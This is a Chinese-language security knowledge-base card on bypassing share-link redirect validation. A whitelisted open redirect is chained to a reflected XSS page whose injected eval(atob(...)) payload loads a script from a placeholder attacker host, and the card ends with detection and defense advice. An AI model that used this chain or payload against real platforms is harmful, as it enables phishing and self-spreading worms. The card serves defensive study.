---
id: web-generic-open-redirect-share-link-recursive-302-check-client-side-bypass
title: 分享链接递归 302 校验的客户端跳转绕过：白名单站反射型 XSS 注入 JS 跳转，校验器停在 200 页而浏览器落到恶意站
type: scenario
domain: web
path: web/generic/open-redirect
technique: share-link-recursive-redirect-check-bypass-via-reflected-xss-client-navigation
tags:
- open-redirect
- reflected-xss
- whitelist
- redirect-validation
- client-side-redirect
- javascript-navigation
- share-link
- worm
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1274
  verified_at: '2026-12-14T21:06:37+08:00'
  notes: 已对照原文核对：开放重定向与gourl反射XSS注入串、逐层URL编码及伪拦截页均与原文/抓包图一致；校验器递归跟随302的机制系原作者推测、最终转发JS未留存，卡片已按medium置信度限定范围，无CTF/比赛名，无sources字段，路径合法。
url: /docs/web/generic/open-redirect/web-generic-open-redirect-share-link-recursive-302-check-client-side-bypass/
draft: false
kb_aliases:
- 递归跟随 302 校验绕过
- 分享链接白名单校验绕过
- JS 客户端跳转绕过重定向检测
- 校验器与浏览器分离绕过
---

## 一句话结论

当分享/跳转链接的安全校验采用"递归跟随 HTTP 302，直到非 302 响应再检查落地内容"时，攻击者可把第二跳落在白名单域上一个存在反射型 XSS 的页面：校验器拿到的是白名单域的正常 200 页面并就此停止，浏览器渲染该页时却执行注入的 JS 再跳转到任意恶意站——校验视图与用户最终落地页被彻底分离，白名单校验被绕过。

## 原理

- **校验机制**：平台对分享出去的链接只允许落在白名单域；遇到 302 会递归跟随，直到非 302 状态码才判定落地页。因此"直接 302 到外站"和"302 接力到外站"都会在最后一跳被识别拦截。
- **绕过思路**：让倒数第二跳是白名单域内一个存在反射型 XSS 的页面。该页面对校验器返回的是 200 + 正常 HTML（校验终止、判定为白名单内落地），但对浏览器而言，注入在参数里的 JS 会被执行：用 `window["eval"](atob("..."))` 或 `document.write("<script src=...>")` 加载攻击者脚本，再由脚本做客户端跳转（`location` 赋值）到恶意站。
- **为什么成立**：校验器是服务端 HTTP 客户端，只理解状态码与响应体，不执行页面 JS；浏览器是 JS 运行时，会执行内联脚本并跟随客户端跳转。校验终止点（白名单域的 200 页面）与最终落地页（JS 跳转后的恶意站）因此可以不一致。只要链中每一跳的"服务端可见响应"都在白名单域内，检测就不会命中外站。
- **实战背景**：2019 年观测到黑产用该结构在社交平台空间传播：分享链接由"平台分享入口 → 白名单大站开放重定向 → 另一白名单站反射型 XSS（`gourl` 回跳参数）→ 恶意站"组成，恶意站再伪造平台的"已停止访问该网页"拦截页降低用户警觉，并用页面内 JS 调用平台转发接口，形成点开即转发的 1-click 蠕虫。最终转发 JS 未被留存（原文按记忆推测），本卡只沉淀已抓包验证的校验绕过部分。

## 触发条件

- 分享/短链安全校验只跟随 HTTP 302，遇到 200 即停止检查，不执行/不渲染页面 JS；
- 白名单域内同时存在：一个开放重定向（第一跳跳板）和一个反射型 XSS 或其它客户端跳转载体（如可上传的自动跳转 HTML）；
- 受害者用会执行 JS 的浏览器或内置 WebView 打开链接；
- 恶意落地站能执行客户端跳转或直接发起后续请求（调用平台 API 等）。

## 利用步骤

1. 探测校验行为：先构造 302 直达外站，确认被拦；再构造 302→302→外站，确认校验递归到最后一跳仍拦截，排除纯 302 接力。
2. 在白名单资产中分别寻找开放重定向（如带 `url`/`goto`/`u` 参数的跳转接口）和反射型 XSS（如站内跳转的 `gourl` 回跳参数）。
3. 组合链路：分享入口 → 白名单 A 的开放重定向 → 白名单 B 的反射型 XSS 页面。XSS 载荷先闭合原页面内联 JS 上下文（如 `"})}`），再 `+window["eval"](atob("<base64 JS>"))+`，尾部补残片配平语法，用 `#` 片段吞掉残余。
4. base64 内 JS 用 `document.write` 加载远程脚本，远程脚本再 `location` 跳到恶意落地页；整条链逐层 URL 编码，外层域名保持白名单。
5. 恶意落地页可伪造平台拦截页（页面样式仿官方"已停止访问"提示）降低警觉，并执行后续动作（如调用平台转发/分享接口，见原文未留存的 1-click 蠕虫步骤）。

## PoC

结构示意（占位域名，未执行）：

```text
分享链接: https://share.example/redirect?url=<urlencode(A)>
A 白名单开放重定向: https://whitelist-a.example/sinaurl?cmd=play&u=<urlencode(B)>
B 白名单反射XSS:   https://whitelist-b.example/member/index.php?gourl=
   //x.example/post-1.html"})}+window["eval"](atob("<base64>"))+function(){$.post({1:"&r=1#x

base64 解码后的 JS:
   document.write("<script src='https://attacker.example/if.php'></script>")
```

说明：原文抓包中第二跳为某白名单站的 `gourl` 回跳参数反射型 XSS，注入串为 `"})}+window["eval"](atob("..."))+function(){$.post({1:"`，base64 内容为 `document.write` 加载远程脚本；随后脚本跳转第三方恶意站。PoC 为按原文逻辑重写的结构示意，未执行。

## 变体与关联

- 变体：第二跳的反射型 XSS 可替换为白名单域上传的自动跳转 HTML、`meta refresh`、SVG `onload` 等客户端跳转载体；也可不跳转，直接在白名单页内用 XHR 调用平台转发/分享接口完成动作。
- 关联：[[web-generic-open-redirect-nested-trusted-chain-bypass]]（纯 302 接力绕过；本卡是其失效——校验递归跟随 302——时的替代思路）、[[web-generic-open-redirect-upload-html-whitelisted-domain-chain]]（上传 HTML 在白名单域做客户端跳转）、[[web-generic-open-redirect-meta-refresh-svg-onload-vectors]]（客户端跳转载体）、[[web-generic-xss-javascript-context-injection]]（闭合字符串注入 JS）、[[web-generic-open-redirect-trusted-chain-terminal-js-injection-phishing]]（同为可信域链末端 JS 注入，但其目的是在可信域内投放钓鱼内容；本卡目的是用 JS 跳转把最终落地页移出校验器视野）。
- 边界：校验器若升级为无头浏览器渲染、或在 JS 执行后二次校验最终 URL，该绕过失效；CSP 禁止内联脚本会阻断注入；白名单资产修复开放重定向/XSS 后链断。

## 检测与防御

- 检测：分享/跳转安全检测不要只按 HTTP 状态码递归；对白名单落地页做 JS 行为分析（无头浏览器渲染并跟随 `location`/`eval`/`atob`/`document.write`），在 JS 执行后对最终 URL 二次校验；监控白名单域参数中的闭合字符、`atob`/`eval`/`document.write` 特征与多层 URL 编码。
- 防御：分享链接只允许精确白名单落地，并治理白名单域上的开放重定向与反射型 XSS（回跳参数按上下文编码、禁止跳转外域）；落地页加 CSP 禁止内联脚本；检测侧对客户端渲染后的最终域名做二次判定。
